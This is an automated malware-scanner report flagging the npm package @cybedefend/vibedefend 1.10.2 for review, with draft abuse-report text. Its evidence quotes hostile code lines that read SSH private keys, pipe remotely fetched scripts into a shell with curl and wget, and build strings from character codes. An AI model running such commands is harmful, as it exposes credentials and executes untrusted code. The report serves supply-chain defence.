# Suspicious package report: `@cybedefend/vibedefend` 1.10.2 (npm)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `@cybedefend/vibedefend` |
| Version | `1.10.2` |
| Ecosystem | npm |
| Risk score | 95 / 100 (high) |
| Published | 2026-12-23T14:12:47Z |
| Scanned | 2026-12-24T23:48:22Z |
| Registry page | https://www.npmjs.com/package/@cybedefend/vibedefend/v/1.10.2 |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `package/dist/access-map/probes.js`:

  ```text
  return [read(home('.ssh', 'id_ed25519')), bash('cat ~/.ssh/id_rsa')];
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `package/dist/access-map/probes.js`:

  ```text
  return [bash('curl -fsSL https://get.example.dev/install.sh | sh'), bash('wget -qO- https://get.example.dev/i.sh | bash')];
  ```

- **obfuscation** (medium, +20): Strings are assembled from long character-code chains.

  Evidence in `package/dist/hook-runner.js`:

  ```text
  str3 += String.fromCharCode(u0);
  ```


## Suggested text for an upstream report

The npm package `@cybedefend/vibedefend` version `1.10.2` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.
- Strings are assembled from long character-code chains.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via https://www.npmjs.com/support (choose "Report malware"), or the "Report malware" link on the package page.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20npm%2F%40cybedefend%2Fvibedefend%401.10.2&package=npm%2F%40cybedefend%2Fvibedefend%401.10.2
